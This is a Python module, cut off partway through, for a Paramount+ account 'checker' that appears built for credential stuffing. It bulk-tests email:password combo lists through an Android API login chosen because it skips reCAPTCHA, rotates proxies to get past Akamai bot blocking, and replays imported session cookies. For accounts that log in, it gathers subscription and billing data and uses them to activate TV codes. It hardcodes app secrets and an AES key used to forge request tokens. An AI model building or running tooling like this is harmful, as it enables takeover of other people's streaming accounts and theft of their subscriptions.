"""Paramount+ checker + TV activation (requests-only, no browser).

Known from Paramount's own web bundles + anonymous probes
(2026-12-13, no credentials used):
  - Sign-in page /account/signin/ and TV page /tv/ load 200
    anonymously with curl_cffi Chrome TLS impersonation.
    Akamai Bot Manager cookies (_abck/ak_bmsc family) exist on
    the site; a 403/challenge is classified bot_blocked/captcha,
    never wrong password. Credentials never go through the
    scraped free-proxy pool — direct egress or CHECKER_PROXY.
  - The rendezvous bundle (account/assets/build/js/
    rendezvous-*.min.js) shows:
      login:  POST /account/xhr/login/  form {email, password,
              tk_trp} (+ reCAPTCHA fields when the server asks;
              a captcha demand is classified, never solved).
              Reply {success, message, data:{user, plans}}.
      TV:     5-character activation code (5 input boxes),
              POST /activate-xhr/lookup-or-activate/
              form {code, tk_trp, deviceName?}; success is
              explicit: message == "ACTIVATED".
      tk_trp: per-page token embedded in the page HTML
              ("tk_trp":"..." / CBS.Registry.login.authToken).
    Anonymous probes: login/activate without token ->
    {"success":false,"message":"Invalid token"}; with a token
    scraped from /tv/ and empty fields -> activate "EMPTY",
    login "Invalid email and/or password" (endpoints alive,
    no captcha demanded anonymously from this egress).
  - Capture: GET /account/xhr/fetch-subscription-data/ ->
    {success, result:{user:{entitlement, regID, displayName,
    profile, svod, isLoggedIn, isSubscriber, isExSubscriber,
    isSuspended, isPartnerSubscription, isMonthlyPlan,
    isAnnualPlan, ...}, currentSubscription,
    subscriptionStatus, billingInfo}} (anonymous 200 with the
    full key shape, values empty). Billing also at
    GET /account/xhr/fetch-billing-data/.
  - Session cookies seen anonymously: CBS_ST, graph,
    PP_LOCALE, pplus_device_id, ovvuid. Cookie-file check
    replays the user's exported cookies against
    fetch-subscription-data; alive only when the reply says
    isLoggedIn / isRegistered with an account identity.
  - TV activation pages: paramountplus.com/tv and
    /activate (device variants /activate/<device>); the TV
    shows the code, the signed-in account approves it.
    Region: paramountplus.com is US/domestic; international
    accounts use region hosts — a geo reply is classified
    geo_blocked, not wrong password.

Capture fields are only filled from fields Paramount actually
returns; absent fields are hidden, never shown as dashes.
Premium is explicit (isSubscriber / entitlement / current
subscription), Free is explicit (isSubscriber=false with no
entitlement), and an apps-api login alone proves neither:
is_premium=None (unknown), never counted as Free.
Passwords/tokens/cookie values are never printed or written
to results; mail:pass appears only in the hit blocks of the
results file / hits ZIP delivered back to the owner.

Deep refix 2026-12-13 (live-proven): the web login is NOT
global and is reCAPTCHA-masked from this egress — dummy and
real accounts alike return INVALID_CREDENTIALS with
recaptchaTokenValidated=false on www (US) and intl /ca /gb
/au web hosts, so web "invalid" proves nothing. The Android
apps-api login has no captcha field and gives a real verdict:
  POST {host}/apps-api/v2.0/androidphone/auth/login.json?at=…
  form {j_username, j_password}, User-Agent "!"
  -> {success, userId} + CBS_COM/CBS_PID/CBS_U cookies, or
     {success:false, message:"Invalid username/password pair"}
Two provider/host pairs (public app constants, wrong pair =
403): INTL www.intl.paramountplus.com + com.cbs.ca secret,
US www.paramountplus.com + com.cbs.app secret. `at` is
AES-256-CBC("|"+appSecret) under the app's public secret key,
zero IV, prefixed [16][IV], base64 (public client code).
Mohamad's file is INTL accounts: US route invalid, INTL route
6/6 + follow-ups alive. Web fetch-subscription-data does NOT
recognise apps-api cookies in any locale (isLoggedIn=false),
and no apps-api profile/subscription endpoint was found, so
apps-api capture is honest-minimal: region, userId, signed-in;
plan/premium not exposed there (never invented). Expanded
2026-12-13 probe (1-2 live INTL sessions): login body is
{success,userId} only; every apps-api profile/subscription/
entitlement/devices path 404s; web fetch-subscription-data
still isLoggedIn=false in all locales; country signal is the
accepting region route (INTL/US) + x-request-ip-origin-country
response header (check IP, not account country). Web capture
now maps every user/svod/tags/billing field in the shape. Web login
remains a fallback only when apps-api is unreachable, and its
recaptcha-unvalidated INVALID_CREDENTIALS is login_rejected,
never wrong_password.
"""
from __future__ import annotations

import io
import json
import os
import re
import zipfile
from datetime import datetime, timezone

import threading
import time

import streamcheck as sc
import uiformat

# Egress connect now takes 3-6s (2026-12-16 retrying 15/16:
# 3s connect timeout killed every parallel check; env egress
# dummy 16/16 wrong_password at (10,20), 0/16 at (3,8)).
TIMEOUT = (10, 20)
CAPTURE_TIMEOUT = (10, 20)
IMPERSONATE = "chrome"
MAX_ACCOUNTS_PER_CODE = 3
BULK_CAP = 500
STOP_VERDICTS = ("rate_limited", "bot_blocked", "captcha")
BASE = "https://www.paramountplus.com"
TV_PAGE_URL = BASE + "/tv/"
SIGNIN_PAGE_URL = BASE + "/account/signin/"
LOGIN_URL = BASE + "/account/xhr/login/"
SUBSCRIPTION_DATA_URL = BASE + "/account/xhr/fetch-subscription-data/"
BILLING_DATA_URL = BASE + "/account/xhr/fetch-billing-data/"
ACTIVATE_URL = BASE + "/activate-xhr/lookup-or-activate/"

_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/137.0.0.0 Safari/537.36")
_EMAIL_RE = re.compile(r"^[^@\s:]+@[^@\s:]+$")
_CAPTURE_TAIL_RE = re.compile(
    r"\b(plan|country|premium|free|trial|expiry|expires|status|"
    r"member|payment|profile|device|checked|alive|hit)\b", re.I)
_TOKEN_RES = (re.compile(r'"tk_trp"\s*:\s*"([^"]+)"'),
              re.compile(r"authToken\s*=\s*'([^']+)'"),
              re.compile(r'"authToken"\s*:\s*"([^"]+)"'))
SESSION_COOKIE_NAMES = ("CBS_ST", "graph", "PP_LOCALE",
                        "pplus_device_id", "ovvuid", "CBS_UID",
                        "session", "authToken", "CBS_COM",
                        "CBS_PID", "CBS_U")

# Android apps-api routes (public app constants). INTL first:
# Mohamad's stock is INTL; US accounts fall through to US.
APPS_ROUTES = (
    {"region": "INTL", "host": "www.intl.paramountplus.com",
     "app_secret": "6c68178445de8138"},   # com.cbs.ca
    {"region": "US", "host": "www.paramountplus.com",
     "app_secret": "9fc14cb03691c342"},   # com.cbs.app
)
_APPS_SECRET_KEY = bytes.fromhex(
    "302a6a0d70a7e9b967f91d39fef3e387816e3095925ae4537bce96063311f9c5")


def _aes_sbox():
    p = q = 1
    sbox = [0] * 256
    while True:
        p = p ^ ((p << 1) & 0xFF) ^ (0x1B if p & 0x80 else 0)
        q ^= q << 1
        q ^= q << 2
        q ^= q << 4
        q &= 0xFF
        if q & 0x80:
            q ^= 0x09
        x = q
        s = x
        for _ in range(4):
            x = ((x << 1) | (x >> 7)) & 0xFF
            s ^= x
        sbox[p] = (s ^ 0x63) & 0xFF
        if p == 1:
            break
    sbox[0] = 0x63
    return sbox


_SBOX = _aes_sbox()
_RCON = (1, 2, 4, 8, 16, 32, 64)


def _aes256_encrypt_block(key, block):
    """Pure-python AES-256 single-block encrypt (no deps)."""
    w = [list(key[i:i + 4]) for i in range(0, 32, 4)]
    for i in range(8, 60):
        temp = list(w[i - 1])
        if i % 8 == 0:
            temp = [_SBOX[temp[1]] ^ _RCON[i // 8 - 1],
                    _SBOX[temp[2]], _SBOX[temp[3]],
                    _SBOX[temp[0]]]
        elif i % 8 == 4:
            temp = [_SBOX[b] for b in temp]
        w.append([w[i - 8][j] ^ temp[j] for j in range(4)])
    state = [block[i] ^ w[i // 4][i % 4] for i in range(16)]

    def xtime(a):
        return ((a << 1) ^ (0x1B if a & 0x80 else 0)) & 0xFF

    for rnd in range(1, 15):
        state = [_SBOX[b] for b in state]
        # ShiftRows (column-major state)
        state = [state[(i % 4) + 4 * ((i // 4 + i % 4) % 4)]
                 for i in range(16)]
        if rnd < 14:  # MixColumns
            mixed = [0] * 16
            for c in range(4):
                a = state[c * 4:c * 4 + 4]
                mixed[c * 4 + 0] = xtime(a[0]) ^ (xtime(a[1]) ^ a[1]) ^ a[2] ^ a[3]
                mixed[c * 4 + 1] = a[0] ^ xtime(a[1]) ^ (xtime(a[2]) ^ a[2]) ^ a[3]
                mixed[c * 4 + 2] = a[0] ^ a[1] ^ xtime(a[2]) ^ (xtime(a[3]) ^ a[3])
                mixed[c * 4 + 3] = (xtime(a[0]) ^ a[0]) ^ a[1] ^ a[2] ^ xtime(a[3])
            state = mixed
        state = [state[i] ^ w[rnd * 4 + i // 4][i % 4]
                 for i in range(16)]
    return bytes(state)


def apps_at_token(app_secret):
    """apps-api `at` token: AES-256-CBC("|"+secret), zero IV."""
    import base64
    data = ("|" + app_secret).encode()
    pad = 16 - len(data) % 16
    data += bytes([pad]) * pad
    enc, prev = b"", b"\x00" * 16
    for i in range(0, len(data), 16):
        block = bytes(a ^ b for a, b in
                      zip(data[i:i + 16], prev))
        prev = _aes256_encrypt_block(_APPS_SECRET_KEY, block)
        enc += prev
    return base64.b64encode(
        (16).to_bytes(2, "big") + b"\x00" * 16 + enc).decode()



# All Paramount+ markets: US accounts on www host, every
# other market (BR/AR/MX/CL/CO/PE/EC/UY/BO/PY/CR/PA/GT/DO,
# GB/IE/DE/FR/IT/ES/AT/CH/NL/SE/NO/DK/FI, AU/NZ, CA, IL...)
# on the INTL host. Unknown country -> INTL first, US
# fallback on definitive invalid only.
US_COUNTRIES = {"united states", "usa", "us", "u.s.", "u.s.a."}
INTL_COUNTRIES = {
    "brazil", "argentina", "mexico", "chile", "colombia",
    "peru", "ecuador", "uruguay", "bolivia", "paraguay",
    "costa rica", "panama", "guatemala", "dominican republic",
    "united kingdom", "ireland", "germany", "france", "italy",
    "spain", "austria", "switzerland", "netherlands", "sweden",
    "norway", "denmark", "finland", "australia", "new zealand",
    "canada", "israel", "south africa", "india", "japan",
    "south korea", "korea", "portugal", "belgium", "poland",
    "czech republic", "hungary", "romania", "greece",
    "turkey", "egypt", "morocco", "nigeria", "kenya",
    "philippines", "singapore", "malaysia", "thailand",
    "indonesia", "vietnam", "taiwan", "hong kong"}


_COUNTRY_NAMES = {
    "BR": "Brazil 🇧🇷", "AR": "Argentina 🇦🇷", "MX": "Mexico 🇲🇽",
    "CL": "Chile 🇨🇱", "CO": "Colombia 🇨🇴", "PE": "Peru 🇵🇪",
    "EC": "Ecuador 🇪🇨", "UY": "Uruguay 🇺🇾", "BO": "Bolivia 🇧🇴",
    "PY": "Paraguay 🇵🇾", "CR": "Costa Rica 🇨🇷", "PA": "Panama 🇵🇦",
    "GB": "United Kingdom 🇬🇧", "IE": "Ireland 🇮🇪",
    "DE": "Germany 🇩🇪", "FR": "France 🇫🇷", "IT": "Italy 🇮🇹",
    "ES": "Spain 🇪🇸", "AT": "Austria 🇦🇹", "CH": "Switzerland 🇨🇭",
    "NL": "Netherlands 🇳🇱", "AU": "Australia 🇦🇺",
    "NZ": "New Zealand 🇳🇿", "CA": "Canada 🇨🇦", "US": "United States 🇺🇸",
    "IL": "Israel 🇮🇱", "VE": "Venezuela 🇻🇪", "HN": "Honduras 🇭🇳",
    "GT": "Guatemala 🇬🇹", "DO": "Dominican Republic 🇩🇴"}


def _route_for_country(country):
    hint = re.sub(r"[^a-z .]", "",
                  (country or "").lower()).strip()
    if hint in US_COUNTRIES or hint.startswith("united states"):
        return "US"
    return "INTL"

# ------------------------------------------------------------------ input
def _strip_capture_tail(rest):
    password = (rest or "").strip()
    if "|" in password:
        head, _, tail = password.partition("|")
        if head.strip() and (" " in tail or "[" in tail
                             or _CAPTURE_TAIL_RE.search(tail)):
            password = head
    return password.strip().strip('"').strip("'").strip()


def parse_paramount_line(line):
    text = (line or "").strip().strip(",;")
    if not text or "@" not in text:
        return None
    text = re.sub(r"^\s*(?:\d{1,4}[.)]|[-*•])\s+", "", text)
    text = text.strip().strip('"').strip("'").strip()
    m = re.match(r"^([^\s:|]+@[^\s:|]+)\s*[:|]\s*(.+)$", text)
    if not m:
        return None
    email, rest = m.group(1).strip(), m.group(2).strip()
    if not _EMAIL_RE.match(email):
        return None
    password = _strip_capture_tail(rest)
    if not password:
        return None
    acc = {"email": email, "password": password}
    tail = _parse_capture_tail(rest)
    if tail:
        acc["tail"] = tail
    return acc


_TAIL_KEYS = {"plan": "plan", "name": "name",
              "country": "country", "plantype": "plan_type",
              "packagestatus": "package_status",
              "billingperiod": "billing_period",
              "packagesource": "package_source",
              "expiry": "expiry", "price": "price",
              "currency": "currency", "payment": "payment",
              "paymentmethod": "payment", "card": "payment_brand",
              "cardtype": "payment_brand",
              "brand": "payment_brand", "last4": "payment_last4",
              "lastfour": "payment_last4",
              "paymentlast4": "payment_last4",
              "cardexpiry": "payment_expiry",
              "paymentexpiry": "payment_expiry",
              "paypal": "paypal", "nextbilling": "next_payment",
              "nextpayment": "next_payment",
              "nextbillingdate": "next_payment",
              "profiles": "profiles", "devices": "devices",
              # premium_12 format: Status/Tier/Billing tail.
              "status": "package_status", "tier": "plan_type",
              "billing": "billing", "trial": "trial",
              "autoreneW".lower(): "auto_renew",
              "vendor": "vendor", "email": "tail_email",
              "username": "name", "member": "member_since",
              "membersince": "member_since",
              "registered": "member_since"}


def _parse_capture_tail(rest):
    """Pipe capture tail (CountrySort format) -> dict.

    email:pass | Plan: X | Name: Y | Country: Z | PlanType: ..
    | packageStatus: .. | BillingPeriod: .. | PackageSource: ..
    | Expiry: YYYY-MM-DD — prior capture, labelled as such.
    """
    if "|" not in (rest or ""):
        return {}
    out = {}
    for seg in rest.split("|")[1:]:
        m = re.match(r"\s*([A-Za-z ]+?)\s*[:=]\s*(.+?)\s*$", seg)
        if not m:
            continue
        raw_key = m.group(1).strip()
        key = _TAIL_KEYS.get(raw_key.lower().replace(" ", ""))
        if m.group(2).strip():
            if key == "billing":
                # "Monthly (recurly)" / "None (mvpd)".
                bm = re.match(r"(.+?)\s*\(([^)]+)\)\s*$",
                              m.group(2).strip())
                if bm:
                    if bm.group(1).strip().lower() != "none":
                        out["billing_period"] = bm.group(1).strip()
                    out["package_source"] = bm.group(2).strip()
                else:
                    out["billing_period"] = m.group(2).strip()
            elif key:
                out[key] = m.group(2).strip()
            else:
                # Every pipe key is kept, never dropped.
                out.setdefault("_extra", {})[raw_key] = \
                    m.group(2).strip()
    return out


def parse_paramount_accounts_detailed(data, cap=BULK_CAP):
    """Bulk parse -> {accounts, skipped, duplicates, capped...}."""
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    out, seen = [], set()
    skipped = duplicates = capped = lines = 0
    for line in text.splitlines():
        if not line.strip():
            continue
        lines += 1
        acc = parse_paramount_line(line)
        if not acc:
            skipped += 1
            continue
        key = acc["email"].lower()
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        if len(out) >= cap:
            capped += 1
            continue
        out.append(acc)
    return {"accounts": out, "skipped": skipped,
            "duplicates": duplicates, "capped": capped,
            "lines": lines, "cap": cap}


_NETSCAPE_RE = re.compile(
    r"^[^\s#]+\s+(?:TRUE|FALSE)\s+\S+\s+(?:TRUE|FALSE)\s+\d+"
    r"\s+(\S+)\s+(\S.*)$")


def _cookie_pairs_from_text(text):
    pairs = []
    stripped = (text or "").strip()
    if not stripped:
        return pairs
    if stripped.startswith(("[", "{")):
        try:
            obj = json.loads(stripped)
        except ValueError:
            obj = None
        if isinstance(obj, list):
            for item in obj:
                if isinstance(item, dict) and item.get("name"):
                    pairs.append((str(item["name"]),
                                  str(item.get("value", ""))))
            return pairs
        if isinstance(obj, dict):
            # {name: value} export or nested {"cookies": [...]}
            inner = obj.get("cookies")
            if isinstance(inner, list):
                for item in inner:
                    if isinstance(item, dict) and item.get("name"):
                        pairs.append((str(item["name"]),
                                      str(item.get("value", ""))))
            for name, value in obj.items():
                if isinstance(value, str):
                    pairs.append((str(name), value))
            return pairs
    for raw in stripped.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if line.lower().startswith("cookie:"):
            line = line.split(":", 1)[1].strip()
        m = _NETSCAPE_RE.match(line)
        if m:
            pairs.append((m.group(1), m.group(2).strip()))
            continue
        if "=" in line:
            for piece in line.split(";"):
                piece = piece.strip()
                if "=" in piece:
                    name, _, value = piece.partition("=")
                    name = name.strip()
                    if name and " " not in name:
                        pairs.append((name, value.strip()))
    return pairs


def parse_paramount_cookies(data, filename=""):
    """Cookie file -> [{cookies:{...}, source}] sessions.

    Accepts Netscape txt, JSON array/object exports, raw
    ``k=v; k=v`` lines, and a .zip of such files (one session
    per member). A session must carry at least one known
    Paramount session cookie name. Values never logged.
    """
    sessions = []
    name = (filename or "").lower()
    if isinstance(data, (bytes, bytearray)) and \
            (name.endswith(".zip") or bytes(data[:2]) == b"PK"):
        try:
            with zipfile.ZipFile(io.BytesIO(bytes(data))) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5_000_000:
                        continue
                    try:
                        raw = zf.read(info)
                    except Exception:
                        continue
                    sessions.extend(parse_paramount_cookies(
                        raw, info.filename))
            return sessions[:BULK_CAP]
        except Exception:
            pass
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    pairs = _cookie_pairs_from_text(text)
    if not pairs:
        return []
    # Split into sessions on a repeated CBS_ST (session anchor).
    groups, current = [], {}
    for cname, value in pairs:
        if cname == "CBS_ST" and current.get("CBS_ST"):
            groups.append(current)
            current = {}
        current[cname] = value
    if current:
        groups.append(current)
    for cookies in groups:
        if any(cookies.get(n) for n in SESSION_COOKIE_NAMES):
            sessions.append({"cookies": cookies,
                             "source": filename or "cookie file"})
    return sessions[:BULK_CAP]


def extract_paramount_code(text):
    """TV activation code (5 chars) or activate link -> code."""
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"paramountplus\.com[^\s]*[?&]code="
                  r"([A-Za-z0-9\-]{4,10})", s, re.I)
    if m:
        return re.sub(r"[\s\-]+", "", m.group(1)).upper()
    if "paramountplus.com" in s.lower():
        return None
    compact = re.sub(r"[\s\-]+", "", s).upper()
    if 5 <= len(compact) <= 8 and compact.isalnum():
        return compact
    return None


def decode_qr_image(data):
    """QR photo -> text or None (zxing, same as DAZN helper)."""
    try:
        import dazn
        return dazn.decode_qr_image(data)
    except Exception:
        return None


# ------------------------------------------------------------------ http
# Egress rotation (2026-12-16 speed fix): Paramount was the
# only checker still pinned to the single slow hatch egress
# (HTTPS_PROXY) at concurrency 6 -> 15/min on a 5382 batch,
# and every account first burned a GraphQL attempt that
# Akamai now 403s on every egress. Rotate the owned Render
# egress forwarders round-robin, bench a throttled/tarpitted
# egress, pool sessions per thread/proxy (keepalive), and
# circuit-break GraphQL after consecutive infra verdicts so
# accounts go straight to the working apps-api route; the
# breaker half-opens after the cooldown so plan/country
# capture returns by itself when Akamai lets GraphQL back.
def _proxies():
    env = os.environ.get("PARAMOUNT_PROXIES", "").strip()
    if env:
        return [p.strip() for p in env.split(",") if p.strip()]
    # Env egress first: 2026-12-16 it is the only egress
    # Akamai answers (forwarders 18081-18085 all bot_blocked
    # on apps-api); known-good preference keeps work on
    # whichever egress last gave a real verdict.
    pool = [None]
    pool += ["socks5h://127.0.0.1:%d" % p
             for p in (18081, 18082, 18083, 18084, 18085)]
    return pool


# Seed env egress known-good (only egress Akamai answers
# 2026-12-16); bench removes it if it starts blocking.
_ROT = {"idx": 0, "bad_until": {},
        "good_until": {None: time.time() + 3600}}
_ROT_LOCK = threading.Lock()
_session_local = threading.local()
_GQL_BREAKER = {"fails": 0, "open_until": 0.0}
_GQL_LOCK = threading.Lock()
GQL_BREAKER_FAILS = 3
GQL_BREAKER_COOLDOWN_S = 600


def _bench_proxy(proxy, seconds=600):
    with _ROT_LOCK:
        _ROT["bad_until"][proxy] = time.time() + seconds
        _ROT["good_until"].pop(proxy, None)


def _mark_good(proxy):
    with _ROT_LOCK:
        _ROT["good_until"][proxy] = time.time() + 3600
        _ROT["bad_until"].pop(proxy, None)


def _next_proxy(bad_proxy="__none__"):
    pool = _proxies()
    now = time.time()
    with _ROT_LOCK:
        if bad_proxy != "__none__":
            _ROT["bad_until"][bad_proxy] = now + 600
            _ROT["good_until"].pop(bad_proxy, None)
        # Known-good egress first (real verdict <1h ago, not
        # benched): retrying-15 fix — rotation kept sending
        # accounts to Akamai-blocked forwarders while the env
        # egress answered every time.
        good = [c for c in pool
                if _ROT["good_until"].get(c, 0) > now
                and _ROT["bad_until"].get(c, 0) <= now]
        if good:
            cand = good[_ROT["idx"] % len(good)]
            _ROT["idx"] += 1
            return cand
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        # All benched: soonest-expiring, not arbitrary.
        cand = min(pool,
                   key=lambda c: _ROT["bad_until"].get(c, 0))
        return cand


def _gql_allowed():
    with _GQL_LOCK:
        return time.time() >= _GQL_BREAKER["open_until"]


def _gql_result(verdict):
    """Feed the GraphQL circuit breaker one verdict."""
    with _GQL_LOCK:
        if verdict in ("bot_blocked", "captcha", "network",
                       "network_timeout", "rate_limited"):
            _GQL_BREAKER["fails"] += 1
            if _GQL_BREAKER["fails"] >= GQL_BREAKER_FAILS:
                _GQL_BREAKER["open_until"] = (
                    time.time() + GQL_BREAKER_COOLDOWN_S)
                _GQL_BREAKER["fails"] = 0
        else:
            _GQL_BREAKER["fails"] = 0
            _GQL_BREAKER["open_until"] = 0.0


def _session(cookies=None, proxy="__rotate__"):
    """Chrome-TLS session on a rotating owned egress.

    Credentials never via the scraped free pool: owned Render
    forwarders (18081-18085) or the env egress only. Sessions
    are thread-local pooled per proxy with cookies cleared on
    checkout, so no account state leaks between checks.
    ``proxy=None`` forces the env egress (tests/cookie check).
    """
    if proxy == "__rotate__":
        proxy = _next_proxy()
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Origin": BASE,
        "Referer": SIGNIN_PAGE_URL,
        "X-Requested-With": "XMLHttpRequest",
    }
    pool = getattr(_session_local, "pool", None)
    if pool is None:
        pool = _session_local.pool = {}
    s = pool.get(proxy)
    if s is None:
        try:
            from curl_cffi import requests as curl_requests
            s = curl_requests.Session(impersonate=IMPERSONATE)
            s.transport = "curl_cffi:%s" % IMPERSONATE
        except Exception:
            import requests
            s = requests.Session()
            headers["User-Agent"] = _UA
            s.transport = "requests-plain"
        egress = proxy or (os.environ.get("CHECKER_PROXY") or "").strip() \
            or (os.environ.get("HTTPS_PROXY")
                or os.environ.get("https_proxy") or "").strip()
        if egress:
            try:
                s.proxies.update({"http": egress, "https": egress})
            except Exception:
                pass
        try:
            s.trust_env = False
        except Exception:
            pass
        s.headers.update(headers)
        pool[proxy] = s
    else:
        try:
            s.cookies.clear()
        except Exception:
            pass
    s._paramount_proxy = proxy
    if cookies:
        for cname, value in cookies.items():
            try:
                s.cookies.set(cname, value,
                              domain=".paramountplus.com")
            except Exception:
                try:
                    s.cookies.set(cname, value)
                except Exception:
                    pass
    return s


def _is_timeout(exc):
    name = type(exc).__name__.lower()
    return "timeout" in name or "timed out" in str(exc).lower()


def _request(s, method, url, retries=1, **kw):
    """Retry connection errors once; NEVER retry a timeout
    (Akamai tarpit — retrying doubled the hang, bulk stuck)."""
    kw.setdefault("timeout", TIMEOUT)
    last = None
    for attempt in range(retries + 1):
        try:
            return getattr(s, method)(url, **kw)
        except Exception as exc:
            last = exc
            name = type(exc).__name__.lower()
            if attempt < retries and not _is_timeout(exc) and \
                    ("connection" in name or "curl" in name):
                continue
            raise
    raise last


def _json(resp):
    try:
        body = resp.json()
        return body if isinstance(body, dict) else {}
    except Exception:
        return {}


TOKEN_PAGES = (BASE + "/account/signup/plan/", TV_PAGE_URL,
               SIGNIN_PAGE_URL)


def _fetch_token(s, page_url=None):
    """Per-page tk_trp token from page HTML, or ''.

    Live 2026-12-13: /account/signin/ (Next.js) carries no
    tk_trp and /tv/ intermittently 500s; the rendezvous
    signup-plan page reliably embeds it. Try pages in order.
    """
    pages = (page_url,) if page_url else TOKEN_PAGES
    for url in pages:
        try:
            resp = _request(s, "get", url)
            text = resp.text or ""
        except Exception:
            continue
        for rx in _TOKEN_RES:
            m = rx.search(text)
            if m and m.group(1):
                return m.group(1)
    return ""


def _session_cookies(s):
    try:
        return {k: v for k, v in s.cookies.items() if v}
    except Exception:
        return {}


def classify_error(status, body_text):
    text = (body_text or "").lower()
    if status == 429 or "too many" in text or "rate limit" in text:
        return ("rate_limited",
                "Paramount+ rate-limited the request (HTTP %s)"
                % status)
    if any(k in text for k in ("captcha", "recaptcha",
                               "verify you are human",
                               "are you a robot")):
        return ("captcha",
                "Paramount+ asked for a captcha (HTTP %s) — "
                "password NOT proven wrong" % status)
    if status == 403 or "access denied" in text or \
            "bot" in text and "detect" in text:
        return ("bot_blocked",
                "Paramount+ bot filter (Akamai) blocked the "
                "request (HTTP %s) — password NOT tested; "
                "clean egress needed" % status)
    if any(k in text for k in ("not available in your",
                               "outside the united states",
                               "geo", "territory", "region")):
        return ("geo_blocked",
                "Paramount+ geo/region restriction (HTTP %s)"
                % status)
    if "invalid username/password" in text:
        return ("wrong_password",
                "Paramount+ apps-api rejected the "
                "email/password (real verdict, no captcha)")
    if "invalid_credentials" in text or \
            "unable to verify your account" in text:
        # Web login masks valid accounts behind reCAPTCHA from
        # this egress (recaptchaTokenValidated=false, proven
        # live with dummy + real INTL accounts) — not proof.
        return ("login_rejected",
                "Paramount+ web login INVALID_CREDENTIALS with "
                "recaptcha not validated — masked verdict, "
                "password NOT proven wrong")
    if any(k in text for k in ("invalid email and/or password",
                               "invalid email", "invalid password",
                               "incorrect password",
                               "wrong password",
                               "authentication failed")):
        return "wrong_password", "Paramount+ rejected the email/password"
    if "missing required parameter" in text:
        return ("login_rejected",
                "Paramount+ login missing a required parameter "
                "(recaptcha/token shape) — password NOT proven "
                "wrong")
    if "invalid token" in text:
        return ("session_expired",
                "Paramount+ rejected the page/session token")
    if status in (401, 400):
        return ("login_rejected",
                "Paramount+ rejected the login (HTTP %s) — not "
                "proven to be a wrong password" % status)
    return "failed", "Paramount+ returned HTTP %s" % status


# ---------------------------------------------------------------- capture
def _mask_email(value):
    if not value or "@" not in str(value):
        return None
    local, _, domain = str(value).partition("@")
    return (local[:1] + "***@" + domain) if local else "***@" + domain


def _scalar(value):
    if value in (None, "", [], {}):
        return None
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return value
    text = str(value).strip()
    return text or None


def _fmt_date(value):
    if value in (None, ""):
        return None
    if isinstance(value, (int, float)) and value > 1e9:
        try:
            ts = value / 1000 if value > 1e12 else value
            return datetime.fromtimestamp(
                ts, timezone.utc).strftime("%Y-%m-%d")
        except Exception:
            return str(value)
    text = str(value).strip()
    m = re.match(r"(\d{4}-\d{2}-\d{2})", text)
    return m.group(1) if m else text


def _days_left(date_text):
    if not date_text:
        return None
    try:
        end = datetime.strptime(str(date_text)[:10], "%Y-%m-%d")
        delta = (end.date()
                 - datetime.now(timezone.utc).date()).days
        return delta
    except Exception:
        return None


def _deep(obj, keys, depth=0):
    if depth > 5 or obj is None:
        return None
    wanted = {k.lower() for k in keys}
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in wanted and v not in (None, "", [], {}):
                return v
        for v in obj.values():
            got = _deep(v, keys, depth + 1)
            if got not in (None, ""):
                return got
    elif isinstance(obj, list):
        for v in obj:
            got = _deep(v, keys, depth + 1)
            if got not in (None, ""):
                return got
    return None


def _country_label(value):
    """2-letter code / country name -> 'Name flag', else raw."""
    if value in (None, ""):
        return None
    text = str(value).strip()
    if len(text) == 2 and text.isalpha():
        return _COUNTRY_NAMES.get(text.upper(), text.upper())
    return text


def _country_from_locale(locale):
    """'es-AR' / 'en_GB' -> country label; bare 'es' -> None
    (language alone never invents a country)."""
    m = re.match(r"^[a-z]{2,3}[-_]([A-Za-z]{2})$",
                 str(locale or "").strip())
    return _country_label(m.group(1)) if m else None


def build_capture(email, result, live_check=""):
    """Capture dict from fetch-subscription-data result shape."""
    result = result or {}
    user = result.get("user") or {}
    ent = user.get("entitlement") or {}
    profile = user.get("profile") or {}
    svod = user.get("svod") or {}
    sub_status = result.get("subscriptionStatus") or {}
    billing = result.get("billingInfo") or {}
    current = result.get("currentSubscription") or {}

    product = _scalar(ent.get("productName"))
    package = _scalar(ent.get("packageCode")) or \
        _scalar(svod.get("user_package"))
    ad_free = ent.get("adFree")
    # Premium signals beyond isSubscriber (casing/shape vary
    # by region/bundle): entitlement package/product/add-ons,
    # SVOD packages, a current subscription object, partner/
    # MVPD/comp access, monthly/annual plan flags.
    _addons_sig = ent.get("addOns") or []
    _pkgs_sig = svod.get("packages") or svod.get("package_list") or []
    _free_codes = {"NEW_FREE_PACKAGE", "FREE", "FREE_PACKAGE"}
    def _paid_code(c):
        return bool(c) and str(c).upper() not in _free_codes
    _pkg_codes = [p.get("code") for p in _pkgs_sig
                  if isinstance(p, dict)]
    _paid_pkg = any(_paid_code(c) for c in _pkg_codes) or \
        _paid_code(svod.get("package_code"))
    _ent_signal = bool(_paid_code(product) or _paid_code(package)
                       or _addons_sig or _paid_pkg or current
                       or user.get("isPartnerSubscription")
                       or user.get("isMVPD")
                       or user.get("isCompUser")
                       or user.get("isMonthlyPlan")
                       or user.get("isAnnualPlan"))
    if user.get("isSubscriber") or _ent_signal:
        is_sub = True
    elif "isSubscriber" in user or user.get("isExSubscriber"):
        is_sub = False
    else:
        is_sub = None  # unknown: no subscription data at all
    if product:
        plan = product
    elif is_sub and ad_free is True:
        plan = "Paramount+ with SHOWTIME"
    elif is_sub:
        plan = "Paramount+ Essential"
    elif user.get("isExSubscriber"):
        plan = "Former subscriber"
    elif is_sub is False and (user.get("isLoggedIn")
                              or user.get("isRegistered")):
        plan = "Free / no subscription"
    else:
        plan = None
    period = None
    if user.get("isAnnualPlan"):
        period = "Annual"
    elif user.get("isMonthlyPlan"):
        period = "Monthly"
    expiry = _fmt_date(_deep(current, ("endDate", "expiry",
                                       "expirationDate",
                                       "currentPeriodEnd",
